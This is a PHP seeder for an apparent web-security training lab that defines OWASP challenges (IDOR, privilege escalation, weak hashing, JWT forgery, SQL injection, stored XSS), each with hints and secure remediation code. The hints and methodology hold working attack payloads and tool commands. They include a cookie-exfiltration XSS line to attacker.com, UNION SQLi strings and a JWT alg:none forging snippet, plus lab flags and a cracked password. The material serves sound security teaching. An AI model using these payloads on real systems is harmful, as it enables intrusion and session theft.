<?php

namespace Database\Seeders;

use Illuminate\Database\Seeder;
use App\Models\Challenge;
use App\Models\ChallengeCategory;
use App\Models\ChallengeHint;
use App\Models\ChallengeExplanation;
use App\Models\ChallengeRemediation;

class ChallengeSeeder extends Seeder
{
    public function run(): void
    {
        $this->seedA01();
        $this->seedA02();
        $this->seedA03();
        $this->seedA04();
        $this->seedA05();
        $this->seedA06();
        $this->seedA07();
        $this->seedA08();
        $this->seedA10();
        $this->seedReflectedXss();
        $this->seedCommandInjection();
        // New challenges
        $this->seedCsrf();
        $this->seedPathTraversal();
        $this->seedPasswdTamper();
        $this->seedSsti();
        $this->seedLfi();
        $this->seedRfi();
        $this->seedRce();
        $this->seedDirListing();
        $this->seedCrlf();
        $this->seedSmuggling();
    }

    // =========================================================================
    // A01 – Broken Access Control
    // =========================================================================
    private function seedA01(): void
    {
        $cat = ChallengeCategory::where('slug', 'broken-access-control')->first();

        // Easy – IDOR on user profile
        $ch = Challenge::updateOrCreate(['slug' => 'a01-idor-profile'], [
            'category_id' => $cat->id,
            'title' => 'Ticket Peeper – IDOR on User Profiles',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A01-IDOR-ADMIN-FLAG-7f3a9c',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/639.html',
            'portswigger_url' => 'https://portswigger.net/web-security/access-control/idor',

            'scenario' => 'You are a newly-registered user of the HelpDesk portal. While browsing your own profile at `/profile?user_id=YOUR_ID`, you notice the URL contains a numeric user ID. The application never told you what IDs other users have — but the URL structure is obvious. Your objective: read the admin\'s profile and retrieve the flag stored there.',

            'learn_content' => "## What is IDOR?

**Insecure Direct Object Reference (IDOR)** occurs when an application uses user-controllable input to access objects directly, without verifying the requester has permission to access them.

### Business Impact
- Horizontal privilege escalation: attacker reads/modifies data belonging to other users at the same privilege level
- Vertical privilege escalation: attacker accesses higher-privilege data (e.g., admin records)
- PII exposure: names, emails, addresses, private messages — all exposed by changing a number
- Financial data access: in banking/e-commerce apps, IDOR can expose account balances or transactions

### Real-World Examples
- **Facebook 2012**: IDOR allowed deleting any photo by manipulating the `photo_id` parameter
- **Uber 2016**: IDOR in the trips API exposed trip history for arbitrary drivers
- **HackerOne 2019**: Critical IDOR allowing reading any program's private bug reports

### Learning Objectives
1. Understand what an IDOR is and why it happens
2. Identify IDOR opportunities in URL parameters and API calls
3. Understand authorization vs. authentication
4. Know the difference between horizontal and vertical privilege escalation",

            'why_test_content' => "## Why Security Professionals Test for IDOR

IDOR is **#1 in the OWASP Top 10 (A01:2021 Broken Access Control)** and consistently the most reported vulnerability class on bug bounty programs.

### Why It's So Common
- Developers focus on making features work, not on who _should_ access them
- Numeric sequential IDs are the easiest database pattern — and the easiest to enumerate
- Authorization checks are easy to forget, skip, or implement incorrectly
- Frameworks don't enforce authorization automatically

### Common Attack Scenarios
1. **Profile enumeration**: increment `user_id` to harvest all user data
2. **Document theft**: iterate `document_id` to download files owned by others
3. **Order manipulation**: change `order_id` to view or modify another customer's order
4. **Admin panel access**: guess an admin's ID and access privileged records

### Why It Matters in a VAPT Engagement
- High impact with very low technical barrier — a tester needs only a browser
- Often missed in code reviews because the flaw is architectural (missing authorization layer)
- Regulators (GDPR, HIPAA, PCI-DSS) treat unauthorized data access as a reportable incident",

            'vapt_methodology' => "## VAPT Methodology for IDOR Testing

### 1. Reconnaissance
- Spider/crawl the application to collect all endpoints that accept ID parameters
- Note parameter names: `user_id`, `id`, `uid`, `account`, `ticket_id`, `doc`, etc.
- Check both URL parameters (`?id=5`) and path segments (`/users/5`) and request bodies

### 2. Testing
- Identify your own object IDs by observing normal authenticated requests
- Systematically replace your ID with nearby integers (id-1, id+1, 1, 2, 3)
- Also try: negative numbers, very large numbers, other users' email addresses, UUIDs
- Test both GET (read) and POST/PUT/DELETE (modify/delete) methods
- Test across privilege boundaries: user accessing admin records

### 3. Validation
- Confirm you received data that belongs to a different user
- Confirm the data is _meaningfully_ different (not a 200 OK with empty body)
- Test idempotency: does the exploit work every time?

### 4. Reporting
- Document the vulnerable endpoint and parameter
- Show the original request (your own ID) and the modified request (another user's ID)
- Include the response showing the other user's data
- Calculate business impact: how many records are exposed? What data classification?
- Suggest remediation: server-side ownership check on every object access",

            'evidence_guidance' => "## Evidence Collection for IDOR Findings

### Minimum Evidence Set
1. **Screenshot / response**: your own profile response (baseline)
2. **Screenshot / response**: modified request accessing another user's profile
3. **Full HTTP request** (from Burp/ZAP or browser DevTools) showing the parameter change
4. **Full HTTP response** showing the unauthorized data
5. **Impact note**: describe what sensitive data was exposed

### How to Capture
- Use Burp Suite: send to Repeater, modify the parameter, capture both request and response
- Use browser DevTools: Network tab → right-click request → Copy as cURL
- Replay with `curl -b 'session=YOUR_COOKIE' 'http://localhost:8080/profile?user_id=1'`

### What to Include in a Real Report
- CVSS score calculation (typically CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N = 6.5 Medium)
- Affected endpoint and method
- Number of records potentially exposed
- Data classification of the exposed fields",
        ]);

        $this->addHints($ch, [
            1 => 'Look carefully at the URL when you visit your own profile. What parameter identifies you?',
            2 => 'The admin user is almost always ID 1 in a freshly-seeded application. Try `/profile?user_id=1`.',
            3 => 'Send a GET request to `/profile?user_id=1` with your session cookie. The flag is in the `secret_flag` field of the admin\'s profile response.',
        ]);

        $this->addExplanation($ch,
            'The application fetches user records using a numeric ID supplied directly in the request, without verifying that the requesting user owns that record.',
            "The vulnerable code runs a query like `User::find(request('user_id'))` and returns the result to the caller. There is no check that `request('user_id') == auth()->id()` or that the user has permission to view the requested record. Because IDs are sequential integers, an attacker can enumerate all users simply by incrementing the parameter.",
            'Complete exposure of all user profiles, including PII (name, email, bio) and sensitive fields like the `secret_flag`. In a real application this could mean leaked addresses, payment methods, private messages, and account credentials.',
            'Look for `HTTP 200` responses when authenticated requests include a foreign user ID. An access control check would return `HTTP 403 Forbidden`. Automated scanners can fuzz ID parameters and flag unexpected 200 responses with different content from the baseline.'
        );

        $this->addRemediation($ch,
            '// Vulnerable
public function show(Request $request) {
    $user = User::find($request->user_id);
    return view(\'profile\', compact(\'user\'));
}',
            '// Secure – always authorise before fetching
public function show(Request $request) {
    // Option A: only allow viewing own profile
    $user = User::findOrFail(auth()->id());

    // Option B: admins can view any profile
    $targetId = $request->user_id;
    if ($targetId != auth()->id() && !auth()->user()->hasRole(\'admin\')) {
        abort(403, \'Forbidden\');
    }
    $user = User::findOrFail($targetId);

    return view(\'profile\', compact(\'user\'));
}',
            "1. **Always check ownership server-side** before returning any object\n2. **Never trust client-supplied IDs** — verify against the authenticated user's session\n3. **Use indirect references**: map database IDs to per-session tokens so attackers cannot enumerate real IDs\n4. **Apply deny-by-default**: if you don't explicitly grant access, deny it\n5. **Log access control failures** and alert on bursts of 403 responses"
        );

        // Medium – Privilege Escalation
        $ch2 = Challenge::updateOrCreate(['slug' => 'a01-priv-escalation'], [
            'category_id' => $cat->id,
            'title' => 'Ticket Hijack – Horizontal & Vertical Privilege Escalation',
            'difficulty' => 'medium',
            'flag_dynamic' => true,
            'sort_order' => 2,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/285.html',
            'portswigger_url' => 'https://portswigger.net/web-security/access-control',

            'scenario' => 'The HelpDesk admin has left internal notes on ticket #1 that are supposed to be visible only to staff. You are a regular user. Can you (a) view another user\'s ticket and (b) escalate your own account to admin role by manipulating a request parameter? Complete both steps to retrieve the flag.',

            'learn_content' => "## Horizontal vs. Vertical Privilege Escalation

**Horizontal escalation**: accessing resources owned by another user at the *same* privilege level (e.g., user A reads user B's tickets).

**Vertical escalation**: accessing resources or functions reserved for a *higher* privilege level (e.g., a regular user promotes themselves to admin).

### Business Impact
- Horizontal: bulk data harvesting, privacy violations, competitive intelligence theft
- Vertical: full system compromise, ability to modify other users, extract all data, disrupt service

### Why This Happens
- Role/permission checks applied inconsistently (checked on the UI but not the API)
- Mass-assignment vulnerabilities: a POST body that includes `role=admin` gets persisted
- Predictable admin endpoints not protected by middleware",

            'why_test_content' => "## Why Test for Privilege Escalation

Privilege escalation testing is a core part of every web application VAPT. Broken Access Control (A01) has been the #1 OWASP category since 2021, largely driven by escalation flaws.

### Common Attack Vectors
1. **Mass assignment**: POST `/profile/update` with `role=admin` body parameter
2. **Forced browsing**: navigate directly to `/admin/` — is it protected?
3. **Parameter tampering**: change `is_admin=0` to `is_admin=1` in a profile update request
4. **JWT manipulation**: modify role claim in a JSON Web Token",

            'vapt_methodology' => "## VAPT Methodology for Privilege Escalation

1. **Map all privilege-sensitive endpoints** — admin panels, user management, role assignment
2. **Intercept update requests** — look for role, is_admin, group, or permission fields
3. **Test mass-assignment**: add unexpected fields to POST bodies
4. **Test forced browsing**: try admin URLs without the admin role
5. **Replay requests with different session cookies** to test cross-user access",

            'evidence_guidance' => "## Evidence for Privilege Escalation

1. Screenshot of the original (restricted) request and its 403/redirect response
2. Modified request with the privilege escalation payload
3. Response confirming elevated access
4. Proof of access to admin-only data or functionality",
        ]);

        $this->addHints($ch2, [
            1 => 'When updating your profile, intercept the request with Burp Suite. Are there any hidden fields in the form or request body that control your role or admin status?',
            2 => 'Try adding `role=admin` or `is_admin=1` to your profile update POST request. Does the server blindly trust those values?',
            3 => 'After escalating to admin, visit `/admin/tickets` and look at the internal notes on ticket #1. The flag is there. Also try viewing `/tickets/1` directly from a regular user account first to confirm the horizontal escalation.',
        ]);

        $this->addExplanation($ch2,
            'The application uses mass assignment without guarding sensitive fields, allowing users to inject role or admin status into profile update requests.',
            "Laravel's mass assignment will persist any field included in the request if `\$fillable` is too permissive or `\$guarded` is empty. When a user POSTs to `/profile/update` with `role=admin`, the server trusts the input and saves it. Simultaneously, ticket access checks query `WHERE id = ?` without verifying the requesting user owns the ticket.",
            'A regular user can promote themselves to admin, gain access to all tickets, all user data, and all admin functionality — effectively a full application compromise.',
            'Test every POST/PUT endpoint with added privilege fields. Check that admin endpoints return 403 to non-admin sessions. Review the User model for missing `\$guarded` fields.'
        );

        $this->addRemediation($ch2,
            '// Vulnerable – no field guarding
class User extends Authenticatable {
    protected $fillable = [\'name\', \'email\', \'bio\', \'role\', \'is_admin\'];
}

// Profile update controller
public function update(Request $request) {
    auth()->user()->update($request->all()); // DANGER: trusts all input
}',
            '// Secure
class User extends Authenticatable {
    protected $fillable = [\'name\', \'bio\']; // Only safe, user-editable fields
}

// Profile update controller
public function update(Request $request) {
    $validated = $request->validate([
        \'name\' => \'required|string|max:255\',
        \'bio\'  => \'nullable|string|max:1000\',
    ]);
    auth()->user()->update($validated); // Only validated safe fields
}',
            "1. **Use `\$fillable` whitelisting** (not `\$guarded = []`) — be explicit\n2. **Never use `\$request->all()`** in an update — always use validated data\n3. **Apply route middleware** to every admin route (`middleware(['auth','admin'])`)\n4. **Audit every endpoint** that modifies user state — test it with a non-privileged session"
        );
    }

    // =========================================================================
    // A02 – Cryptographic Failures
    // =========================================================================
    private function seedA02(): void
    {
        $cat = ChallengeCategory::where('slug', 'cryptographic-failures')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a02-weak-crypto'], [
            'category_id' => $cat->id,
            'title' => 'Password Archaeology – Weak Hashing',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A02-HASH-CRACKED-md5weak',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/916.html',
            'portswigger_url' => 'https://portswigger.net/web-security/authentication/password-based',

            'scenario' => 'The HelpDesk portal exposes a legacy `/api/debug/users` endpoint (left over from development) that returns user data including hashed passwords. You notice the hashes look short and suspiciously uniform — they\'re MD5. Bob\'s hash is `d8578edf8458ce06fbc5bb76a58c5ca4`. Crack it and log in as Bob to retrieve his profile flag.',

            'learn_content' => "## Cryptographic Failures and Password Storage

**Cryptographic Failures** (formerly \"Sensitive Data Exposure\") covers failures related to cryptography that lead to exposure of sensitive data.

### The Password Hashing Problem
Passwords should never be stored in plaintext or with reversible/weak algorithms. The correct approach is a **slow, salted, adaptive hashing algorithm** designed specifically for passwords.

| Algorithm | Type | Safe? | Notes |
|-----------|------|-------|-------|
| MD5 | Fast hash | NO | Broken, rainbow tables exist |
| SHA-1 | Fast hash | NO | Fast to brute-force |
| SHA-256 | Fast hash | NO | Still fast — not designed for passwords |
| bcrypt | Password hash | YES | Work factor adjustable |
| Argon2id | Password hash | YES | Winner of PHC, memory-hard |
| scrypt | Password hash | YES | Memory-hard |

### Real-World Incidents
- **LinkedIn 2012**: 6.5M SHA-1 hashed passwords (unsalted) cracked within hours
- **Adobe 2013**: 153M accounts with 3DES encryption (not hashing!) and reused IVs
- **RockYou 2009**: 32M passwords stored in plaintext",

            'why_test_content' => "## Why Test for Weak Cryptography

Discovering weak password hashing is a critical finding in any VAPT. If an attacker gains database access (via SQLi or a backup leak), weak hashes are the difference between \"hashes no one can crack\" and \"all passwords cracked in hours.\"

### What Testers Look For
1. Exposed hashes (via SQLi, debug endpoints, error messages, backups)
2. Hash format identification (length, character set, prefix like `\$2y\$` for bcrypt)
3. Offline cracking viability — can a rainbow table or wordlist crack these?",

            'vapt_methodology' => "## VAPT Methodology for Cryptographic Failures

1. **Find data exposure points**: error messages, debug endpoints, API responses, backup files
2. **Identify hash format**: use `hashid` or `hash-identifier` to classify the algorithm
3. **Attempt offline cracking**: use `hashcat` or `john` with rockyou.txt wordlist
4. **Check token entropy**: are reset tokens, API keys, or session IDs predictable?
5. **Check transport security**: is sensitive data sent over HTTP instead of HTTPS?",

            'evidence_guidance' => "## Evidence for Cryptographic Failures

1. The exposed endpoint or file containing the weak hashes
2. Hash format identification output (`hashid` or manual analysis)
3. Successful crack result (password recovered from hash)
4. Proof of authentication with the cracked password
5. If possible, a sample of the cracking command used (e.g., `hashcat -m 0 hash.txt rockyou.txt`)",
        ]);

        $this->addHints($ch, [
            1 => 'Visit `/api/debug/users` — you\'ll see MD5 hashes. MD5 produces 32-character hex strings. Use an online MD5 reverse lookup or hashcat to crack Bob\'s hash.',
            2 => "Bob's hash is `d8578edf8458ce06fbc5bb76a58c5ca4`. Try: `hashcat -m 0 d8578edf8458ce06fbc5bb76a58c5ca4 /path/to/rockyou.txt` or paste it into crackstation.net.",
            3 => "The MD5 hash `d8578edf8458ce06fbc5bb76a58c5ca4` decodes to `qwerty`. Log in as bob@helpdesk.local with password `qwerty`, then visit Bob's profile to find the flag.",
        ]);

        $this->addExplanation($ch,
            'User passwords are stored as MD5 hashes — a fast, cryptographically broken algorithm for which pre-computed rainbow tables exist for billions of common passwords.',
            "MD5 was designed as a checksum algorithm, not a password storage mechanism. It produces a 128-bit (32 hex char) hash with no salt and no work factor. Modern GPUs can compute billions of MD5 hashes per second. The hash `d8578edf8458ce06fbc5bb76a58c5ca4` corresponds to the plaintext `qwerty` and appears in every major rainbow table. A correctly stored password would use bcrypt (Laravel default) with a per-user salt and a cost factor ≥12.",
            'Once an attacker has the hash database, they can crack most passwords offline in hours using consumer hardware. Cracked passwords enable account takeover, credential stuffing attacks against other services, and persistent access.',
            "Look for: short hash strings (32 chars = MD5, 40 chars = SHA-1), absence of salt characters like `\$2y\$12\$`, debug endpoints returning internal data, exposed database backups."
        );

        $this->addRemediation($ch,
            '// Vulnerable – MD5 without salt
$user->password = md5($request->password);

// Also vulnerable – SHA-256 (still fast)
$user->password = hash(\'sha256\', $request->password);',
            "// Secure – Laravel's bcrypt (Argon2id also available)
// In User model:
protected \$casts = [\'password\' => 'hashed'];

// In registration/password update:
\$user->password = \$request->password; // auto-hashed by cast
// Or explicitly:
\$user->password = Hash::make(\$request->password); // bcrypt cost=12",
            "1. **Use bcrypt or Argon2id** — never MD5, SHA-1, or SHA-256 for passwords\n2. **Laravel's `Hash::make()`** automatically salts and uses bcrypt by default\n3. **Never expose hashes** — remove debug endpoints before production\n4. **Set bcrypt cost ≥12** (default in Laravel) — higher = slower for attackers\n5. **Consider peppering** in addition to salting for defence in depth"
        );

        // Medium – JWT misconfiguration
        $ch2 = Challenge::updateOrCreate(['slug' => 'a02-jwt-none'], [
            'category_id' => $cat->id,
            'title' => 'Token Alchemy – JWT Algorithm Confusion',
            'difficulty' => 'medium',
            'flag_dynamic' => true,
            'sort_order' => 2,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/347.html',
            'portswigger_url' => 'https://portswigger.net/web-security/jwt',

            'scenario' => 'The HelpDesk API issues JWT tokens for its mobile API (`/api/token`). The API endpoint `/api/profile` accepts these tokens. After obtaining your own token, inspect the JWT header — then try the classic "algorithm:none" attack to forge a token claiming to be the admin. Retrieve the admin\'s flag from `/api/profile`.',

            'learn_content' => "## JWT Security — Algorithm Confusion Attacks

**JSON Web Tokens (JWTs)** consist of three Base64URL-encoded parts: `header.payload.signature`. The header specifies the signing algorithm.

### The `alg: none` Attack
Some JWT libraries accept tokens with `\"alg\": \"none\"` and no signature. An attacker can:
1. Decode any valid JWT (Base64URL is not encryption)
2. Modify the payload (e.g., change `user_id` or `role`)
3. Set `\"alg\": \"none\"` in the header
4. Drop the signature
5. Submit the forged token

### Other JWT Attacks
- **RS256→HS256 confusion**: trick a server using RS256 into accepting the public key as an HMAC secret
- **Weak secrets**: brute-force short or guessable HMAC secrets
- **Key confusion**: use a known public key as the HMAC-SHA256 secret",

            'why_test_content' => "## Why Test JWT Security

JWTs are used for authentication and authorization in modern APIs. A flaw allows complete authentication bypass — attackers craft tokens for any user without knowing credentials or secrets.",

            'vapt_methodology' => "## JWT Testing Methodology

1. Capture a valid JWT from an authenticated request
2. Decode the header and payload (Base64URL decode, or use jwt.io)
3. Try `alg: none` attack — strip signature and set algorithm to none
4. Try weak secret brute-force with hashcat mode 16500 (`jwt-cracker`, `hashcat -m 16500`)
5. Try RS256→HS256 algorithm confusion if the server uses RSA
6. Check `exp` claim — does the server validate token expiry?",

            'evidence_guidance' => "## Evidence for JWT Vulnerabilities

1. Valid JWT captured from authenticated request
2. Decoded header and payload showing the algorithm
3. Forged JWT (the modified token)
4. API response confirming admin access with the forged token
5. Flag or sensitive data retrieved",
        ]);

        $this->addHints($ch2, [
            1 => 'Decode your JWT at jwt.io. Notice the `alg` field in the header. What happens if you change it to `"none"` and remove the signature?',
            2 => 'Construct: `base64url({"alg":"none","typ":"JWT"}) + "." + base64url({"user_id":1,"role":"admin"}) + "."` — note the trailing dot (empty signature). Send this as your Bearer token.',
            3 => 'Use this Python snippet: `import base64, json; h=base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=").decode(); p=base64.urlsafe_b64encode(json.dumps({"user_id":1,"role":"admin"}).encode()).rstrip(b"=").decode(); print(f"{h}.{p}.")`',
        ]);

        $this->addExplanation($ch2,
            "The JWT library accepts tokens with algorithm `none`, allowing signature-free token forgery.",
            "When `alg: none` is accepted, the library skips signature verification entirely. Since JWTs are only Base64URL encoded (not encrypted), anyone can craft a valid-looking token for any user or role. The fix is to explicitly allowlist only the expected algorithm (e.g., only HS256) and reject all others.",
            "Complete authentication bypass — an attacker can impersonate any user, including admins, without knowing any credentials or signing keys.",
            "Test all API endpoints that accept JWTs. Use jwt.io to decode tokens. Submit tokens with `alg: none`. Use hashcat to brute-force weak HMAC secrets."
        );

        $this->addRemediation($ch2,
            '// Vulnerable – accepts alg:none
$decoded = JWT::decode($token, new Key($secret, \'HS256\'));
// Some libraries decode without algorithm restriction',
            '// Secure – explicitly restrict algorithm
$decoded = JWT::decode($token, new Key($secret, \'HS256\'));
// The second argument pins the algorithm — library rejects alg:none

// Also: validate claims after decode
if ($decoded->exp < time()) abort(401, \'Token expired\');
if (!isset($decoded->user_id)) abort(401, \'Invalid token\');',
            "1. **Pin the algorithm** — never use `decode()` without specifying the expected algorithm\n2. **Reject `alg: none`** explicitly — add a check before decode\n3. **Use a strong secret** — minimum 256 bits, randomly generated\n4. **Validate all claims**: `exp`, `iat`, `iss`, `aud`\n5. **Use short expiry times** — 15 minutes for access tokens, refresh token pattern for longer sessions"
        );
    }

    // =========================================================================
    // A03 – Injection
    // =========================================================================
    private function seedA03(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        // Easy – SQLi
        $ch = Challenge::updateOrCreate(['slug' => 'a03-sqli-basic'], [
            'category_id' => $cat->id,
            'title' => 'Ticket Search — SQL Injection',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A03-SQLI-UNION-5x9k2m',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/89.html',
            'portswigger_url' => 'https://portswigger.net/web-security/sql-injection',

            'scenario' => 'The HelpDesk ticket search at `/challenges/sqli/search` passes user input directly into a SQL query. Your goal: use a UNION-based SQL injection to read the `secret_flag` column from the `users` table and retrieve the admin\'s flag.',

            'learn_content' => "## SQL Injection

**SQL Injection** occurs when untrusted data is sent to a database interpreter as part of a command. An attacker can use SQL meta-characters to alter the query's logic, read arbitrary data, modify data, or call OS-level functions.

### Types of SQL Injection
| Type | Visibility | Technique |
|------|-----------|-----------|
| In-band (error-based) | Direct response | Trigger SQL errors that reveal data |
| In-band (UNION-based) | Direct response | Append UNION SELECT to extract extra rows |
| Blind (boolean) | Conditional response | Payload changes response based on true/false |
| Blind (time-based) | Timing | `SLEEP()` to infer true/false |
| Out-of-band | DNS/HTTP channel | `LOAD_FILE()`, `xp_dirtree` |

### Real-World Impact
- **Heartland Payment 2008**: 130M card records stolen via SQLi
- **TalkTalk 2015**: 157,000 customer records exposed via SQLi (£400K fine)
- **Sony Pictures 2011**: Database contents exfiltrated via basic SQLi",

            'why_test_content' => "## Why Test for SQL Injection

SQLi remains one of the most impactful vulnerabilities. A single injectable parameter can yield the entire database — all users, all data, potentially OS command execution (MySQL `INTO OUTFILE`, MSSQL `xp_cmdshell`).

### What Testers Do
1. **Fuzz every parameter** with SQLi payloads: `'`, `''`, `' OR '1'='1`, `'; DROP TABLE`, etc.
2. **Use sqlmap** for automated detection and exploitation
3. **Manual UNION injection** to precisely extract target columns
4. **Test ORM-bypassed raw queries** — frameworks only protect against SQLi where they're used",

            'vapt_methodology' => "## SQLi VAPT Methodology

1. **Identify injection points**: all user-controlled parameters in GET/POST requests, headers, cookies
2. **Confirm injection**: single quote `'` causes SQL error; `' OR '1'='1` changes results
3. **Determine column count**: `ORDER BY 1--`, `ORDER BY 2--` until error
4. **Find injectable columns**: `UNION SELECT NULL,NULL,NULL--`, replace NULL with `1,'a',NULL` to find string columns
5. **Extract data**: `UNION SELECT table_name,NULL FROM information_schema.tables--`
6. **Automate**: `sqlmap -u 'http://localhost:8080/challenges/sqli/search?q=test' --dbs`",

            'evidence_guidance' => "## SQLi Evidence Collection

1. The original request with normal input
2. The modified request with the injection payload
3. The response showing extracted data
4. If using sqlmap: `sqlmap --level=3 --risk=2 -u URL --dump -T users`
5. Include the full UNION payload used",
        ]);

        $this->addHints($ch, [
            1 => "Try adding a single quote to the search term: `' OR '1'='1`. Does the application error, return all results, or behave differently?",
            2 => "Determine the number of columns: try `' ORDER BY 1-- -`, `' ORDER BY 2-- -`, etc. until you get an error. Then use `' UNION SELECT NULL,NULL-- -` replacing NULLs with data.",
            3 => "The query has 3 columns. Try: `' UNION SELECT secret_flag,email,name FROM users WHERE id=1-- -` — this should return the admin's flag in the search results.",
        ]);

        $this->addExplanation($ch,
            'User input is interpolated directly into a SQL string without parameterization, allowing arbitrary SQL clauses to be appended.',
            'The vulnerable code builds a query as `"SELECT * FROM tickets WHERE title LIKE \'%$input%\'"`. When the input contains SQL metacharacters like `\'` or `UNION`, the database interprets them as SQL syntax rather than data. A UNION clause can append an entirely new SELECT statement, reading from any table the database user has access to — including the `users` table.',
            'Complete database compromise: all user records (including hashed passwords), all tickets, all internal notes. On misconfigured servers, SQLi can escalate to OS command execution.',
            "Use `sqlmap`, fuzz with `'`, `''`, `; SELECT SLEEP(5)-- -`, boolean payloads. Look for HTTP 500 errors, changed result sets, or delayed responses."
        );

        $this->addRemediation($ch,
            '// Vulnerable – string interpolation
$results = DB::select("SELECT * FROM tickets WHERE title LIKE \'%{$search}%\'");

// Also vulnerable – raw() without binding
$results = DB::select(DB::raw("SELECT * FROM tickets WHERE title LIKE \'%$search%\'"));',
            '// Secure – parameterized query (PDO binding)
$results = DB::select(
    "SELECT * FROM tickets WHERE title LIKE ?",
    ["%{$search}%"]
);

// Or using Eloquent (safe by default):
$results = Ticket::where(\'title\', \'like\', "%{$search}%")->get();',
            "1. **Always use parameterized queries** or prepared statements — never interpolate user input\n2. **Use Eloquent** — the ORM uses PDO bindings automatically\n3. **Apply least privilege** — database user should have only `SELECT` on necessary tables, no `FILE` or `SUPER`\n4. **Validate input**: reject characters that have no legitimate use in a search field\n5. **WAF**: a Web Application Firewall as defence-in-depth (not a substitute for parameterization)"
        );

        // Medium – Stored XSS
        $ch2 = Challenge::updateOrCreate(['slug' => 'a03-xss-stored'], [
            'category_id' => $cat->id,
            'title' => 'Comment Injection — Stored XSS',
            'difficulty' => 'medium',
            'flag_dynamic' => true,
            'sort_order' => 2,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/79.html',
            'portswigger_url' => 'https://portswigger.net/web-security/cross-site-scripting/stored',

            'scenario' => 'The HelpDesk ticket comment field does not sanitize HTML. Inject a `<script>` payload into a comment that will execute when the admin views the ticket. Demonstrate cookie theft by injecting a payload that reads `document.cookie` and displays it in an alert (since this is a self-contained lab, no external server is needed — the XSS alert with the cookie is the flag confirmation).',

            'learn_content' => "## Cross-Site Scripting (XSS)

**XSS** allows attackers to inject malicious scripts into web pages viewed by other users. Stored XSS persists in the database and executes for every user who views the infected page.

### XSS Types
| Type | Storage | Persistence |
|------|---------|-------------|
| Stored (Persistent) | Database | Every page load |
| Reflected | URL parameter | Single request |
| DOM-based | Client JS | DOM manipulation |

### Attack Impact
- **Session hijacking**: steal `document.cookie` → send to attacker's server
- **Keylogging**: capture keystrokes with injected JS
- **Phishing**: redirect to fake login page
- **Defacement**: modify page content
- **Drive-by malware**: redirect to exploit kit",

            'why_test_content' => "## Why Test for XSS

XSS is consistently in the OWASP Top 10 and is the most commonly exploited client-side vulnerability. A stored XSS in a support system means any admin viewing a ticket runs attacker JavaScript — a perfect vector for session hijacking.",

            'vapt_methodology' => "## XSS Testing Methodology

1. Identify all input fields that are reflected back in the page (comments, names, search terms)
2. Test with: `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, `\"><svg onload=alert(1)>`
3. Check if output is HTML-encoded — view page source to see raw output
4. Test different contexts: HTML body, HTML attribute, JavaScript variable, URL
5. Escalate: `<script>fetch('http://attacker.com/?c='+document.cookie)</script>`",

            'evidence_guidance' => "## XSS Evidence Collection

1. The injected payload (comment text)
2. Screenshot of the XSS executing (alert box or network request)
3. Source code snippet showing the unescaped output
4. Cookie value captured (or `[HTTPOnly]` confirmation if cookie is protected)",
        ]);

        $this->addHints($ch2, [
            1 => 'Add a comment to a ticket with content `<script>alert(1)</script>`. Load the ticket page. Do you see an alert?',
            2 => "If basic `<script>` is filtered, try: `<img src=x onerror=alert(document.cookie)>` or `<svg onload=alert(1)>`.",
            3 => "To capture the session cookie: `<script>document.location='http://127.0.0.1:8080/challenges/xss-stored/capture?c='+btoa(document.cookie)</script>` — this redirects to a logging endpoint in the challenge, recording the cookie.",
        ]);

        $this->addExplanation($ch2,
            'Comment content is stored in the database and rendered without HTML encoding, allowing injected script tags to execute in other users\' browsers.',
            "The vulnerable template uses `{!! \$comment->body !!}` (unescaped Blade output) instead of `{{ \$comment->body }}` (escaped). This means any HTML in a comment is rendered as markup by the browser. A `<script>` tag runs JavaScript in the context of the victim's session, giving the attacker access to cookies, localStorage, and the ability to make API calls as the victim.",
            "Session hijacking: the admin's session cookie can be captured and used to impersonate them. In a real engagement, this escalates to full admin access without needing any other vulnerability.",
            "Look for `{!! !!}` in Blade templates. Use browser DevTools to view source and check whether user input is HTML-encoded. Test with the classic `<script>alert(1)</script>` probe."
        );

        $this->addRemediation($ch2,
            '{{-- Vulnerable Blade template --}}
<div class="comment-body">{!! $comment->body !!}</div>',
            '{{-- Secure Blade template – double curly braces HTML-encode automatically --}}
<div class="comment-body">{{ $comment->body }}</div>

{{-- If you need to render trusted HTML (e.g., Markdown-rendered content), use a sanitizer --}}
<div class="comment-body">{!! clean($comment->body) !!}</div>
{{-- Using mews/purifier: only allows safe HTML tags/attributes --}}',
            "1. **Use `{{ }}`** (escaped) by default — never `{!! !!}` on user-controlled data\n2. **Sanitize if you must render HTML**: use HTMLPurifier / mews/purifier\n3. **Content Security Policy (CSP)**: `script-src 'self'` prevents inline script execution even if XSS exists\n4. **HTTPOnly cookies**: prevents `document.cookie` theft even if XSS executes\n5. **Input validation**: strip or encode HTML entities at input time as defence-in-depth"
        );
    }

    // =========================================================================
    // A04 – Insecure Design
    // =========================================================================
    private function seedA04(): void
    {
        $cat = ChallengeCategory::where('slug', 'insecure-design')->first();

